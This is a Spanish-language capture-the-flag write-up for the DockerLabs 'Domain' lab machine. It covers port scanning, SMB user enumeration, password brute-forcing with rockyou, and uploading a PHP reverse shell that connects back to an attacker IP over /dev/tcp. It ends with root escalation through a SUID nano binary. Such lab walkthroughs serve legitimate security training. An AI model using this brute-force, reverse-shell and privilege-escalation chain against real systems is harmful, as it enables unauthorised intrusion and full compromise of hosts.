---
title: Domain DockerLabs WriteUp
published: true
---

En el dia de hoy estaremos resolviendo la maquina ***Domain*** de la plataforma de ***DockerLabs***

Iniciaremos haciendo el reconocimiento inicial

```bash
nmap -p- -sS --min-rate 5000 --open -vvv -n -Pn 172.17.0.2 -oG allPorts

PORT    STATE SERVICE      REASON
80/tcp  open  http         syn-ack ttl 64
139/tcp open  netbios-ssn  syn-ack ttl 64
445/tcp open  microsoft-ds syn-ack ttl 64
```
- **`-p-`**: Escanea el rango completo de puertos.                                         
- **`-sS`**: TCP SYN Scan.                   
- **`--min-rate 5000`**: Envía 5000 paquetes por segundo.                                                                                                                             
- **`--open`**: Filtro de estado.                                                          
- **`-vvv`**: Verbosidad alta.                                                             
- **`-n`**: Evita la resolución DNS.                                                       
- **`-Pn`**: Omite el descubrimiento de hosts.                                                                                                                                        
- **`172.17.0.2`**: Objetivo.                                                              
- **`-oG allPorts`**: Guarda el escaneo en un fichero grepeable.

Procedemos a ver los servicios que corren en esos puertos

```bash
nmap -sCV -p80,139,445 172.17.0.2 -oN targeted

PORT    STATE SERVICE     VERSION
80/tcp  open  http        Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: \xC2\xBFQu\xC3\xA9 es Samba?
139/tcp open  netbios-ssn Samba smbd 4
445/tcp open  netbios-ssn Samba smbd 4
MAC Address: 4A:68:B6:B9:B4:E1 (Unknown)

Host script results:
| smb2-time:
|   date: 2027-01-01T19:45:19
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
```
Al revisar la parte web no encontramos gran cosa, `wappalyzer` nos muestra poca cosa, intentamos hacer fuzzing tampoco encontraremos nada

![captura1](/assets/Domain/cap1.png)

Intentamos listar algun recurso donde tengamos permiso de listar algo haciendo uso de una `NULL Session` pero no conseguimos nada

```bash
smbmap -u '' -p '' -H 172.17.0.2

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 0 authenticated session(s)                                                      
                                                                                                                             
[+] IP: 172.17.0.2:445  Name: domain.dockerlabs                 Status: NULL Session
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        print$                                                  NO ACCESS       Printer Drivers
        html                                                    NO ACCESS       HTML Share
        IPC$                                                    NO ACCESS       IPC Service (e3bf2720cef6 server (Samba, Ubuntu))
[*] Closed 1 connections                                                                                        
```

Procedemos a enumerar el servicio `smb` con ayuda de la herramienta `enum4linux`

```bash
enum4linux 172.17.0.2

 ========================================( Users on 172.17.0.2 )========================================
                                                                                           
index: 0x1 RID: 0x3e8 acb: 0x00000010 Account: james    Name: james     Desc: 
index: 0x2 RID: 0x3e9 acb: 0x00000010 Account: bob      Name: bob       Desc: 
                                                                                                                                                                                      
user:[james] rid:[0x3e8]                                                                   
user:[bob] rid:[0x3e9]
```

Encontramos 2 usuarios `bob` y `james`, intenemos hacer fuerza bruta con ayuda de `netexec`

```bash
nxc smb 172.17.0.2 -u bob -p /usr/share/wordlists/rockyou.txt --ignore-pw-decoding | grep -v "STATUS_LOGON_FAILURE"

SMB                      172.17.0.2      445    E3BF2720CEF6     [*] Unix - Samba (name:E3BF2720CEF6) (domain:E3BF2720CEF6) (signing:False) (SMBv1:None) (Null Auth:True)
SMB                      172.17.0.2      445    E3BF2720CEF6     [+] E3BF2720CEF6\`bob`:`star`
```
Ojo!!!!, conseguimos credenciales validad `bob:star`, validemos ahora en `smbmap`

```bash
smbmap -u 'bob' -p 'star' -H 172.17.0.2

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                      
                                                                                                                             
[+] IP: 172.17.0.2:445  Name: trust.dl                  Status: NULL Session
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        print$                                                  READ ONLY       Printer Drivers
        html                                                    READ, WRITE     HTML Share
        IPC$                                                    NO ACCESS       IPC Service (e3bf2720cef6 server (Samba, Ubuntu))
[*] Closed 1 connections
```
Con el usuario `bob` tenemos permuiso de lectura y de `escritura`, el permiso de escritura puede ser peligroso ya que la web esta hecha en `php`, podriamos subir un php malicioso y ejecutarlo, intentemos eso

Crearemos nuestro php malicioso

```bash
cat revshell.php

<?php system("/bin/bash -c '/bin/bash -i >& /dev/tcp/192.168.1.118/443 0>&1'"); ?>
```
Subamos nuestro fichero malicioso a smb

```
smbclient -U bob //172.17.0.2/html
Password for [WORKGROUP\bob]:star
Try "help" to get a list of possible commands.
smb: \> put revshell.php 
putting file revshell.php as \revshell.php (81.0 kB/s) (average 81.1 kB/s)
smb: \> dir
  .                                   D        0  Fri Jan  1 14:03:40 2027
  ..                                  D        0  Thu Apr 11 02:18:47 2024
  index.html                          N     1832  Thu Apr 11 02:21:43 2024
  revshell.php                        A       83  Fri Jan  1 14:04:02 2027

                97341748 blocks of size 1024. 49495916 blocks available
smb: \> 
```
Pondremos nuestro oyente en nuestra maquina atacante 

```bash
nc -lnvp 443
```
Y activaremos nuestra `revshell.php` desde `http://172.17.0.2/revshell.php`

Y obtendremos 

```bash
nc -lnvp 443
listening on [any] 443 ...
connect to [192.168.1.118] from (UNKNOWN) [172.17.0.2] 37568
bash: cannot set terminal process group (25): Inappropriate ioctl for device
bash: no job control in this shell
www-data@e3bf2720cef6:/var/www/html$
```
Ahora procederemos con el tratamiento de la tty para trabajar mejor

```bash
script /dev/null -c bash
crtl + z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 48 columns 182
```
Como tenemos credenciales para el usuario bob migraremos a su sesion 

```bash
www-data@e3bf2720cef6:/$ su bob 
Password: star
bob@e3bf2720cef6:/$ id
uid=1000(bob) gid=1000(bob) groups=1000(bob)
bob@e3bf2720cef6:/$
```
Ahora a buscar una manera de escalar

Enumerando el sistema al revisar binarios `SUID` encontramos que `nano` tenia permisos de `SUID`

Buscamos en [GTFOBins](https://gtfobins.org/gtfobins/nano/#shell) una manera de spawnear una shell con permisos de root y vemos lo siguiente

![captura2](/assets/Domain/cap2.png)

```bash
nano -s '/bin/sh -p'
```
Se abrira la interfaz de nano y escribiremos

```bash
/bin/bash -p
```
Precionaremos 2 veces `Ctrl + T` y se ejecurara

```bash
bash-5.1# whoami
root
bash-5.1# id
uid=1000(bob) gid=1000(bob) euid=0(root) groups=1000(bob)
bash-5.1#
```

Otra maquina mas que logramos resolver 



